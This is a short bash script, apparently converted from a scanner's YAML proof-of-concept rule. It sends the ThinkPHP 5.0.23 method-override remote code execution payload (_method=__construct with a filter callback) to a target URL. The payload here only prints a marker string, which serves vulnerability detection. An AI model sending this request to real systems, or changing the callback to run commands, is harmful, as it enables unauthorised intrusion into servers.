#!/bin/bash
# Converted from pocs\thinkphp5023-method-rce.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/index.php?s=captcha" "Content-Type:application/x-www-form-urlencoded" "_method=__construct&filter[]=printf&method=GET&server[REQUEST_METHOD]=TmlnaHQgZ2F0aGVycywgYW5%25%25kIG5vdyBteSB3YXRjaCBiZWdpbnMu&get[]=1
"
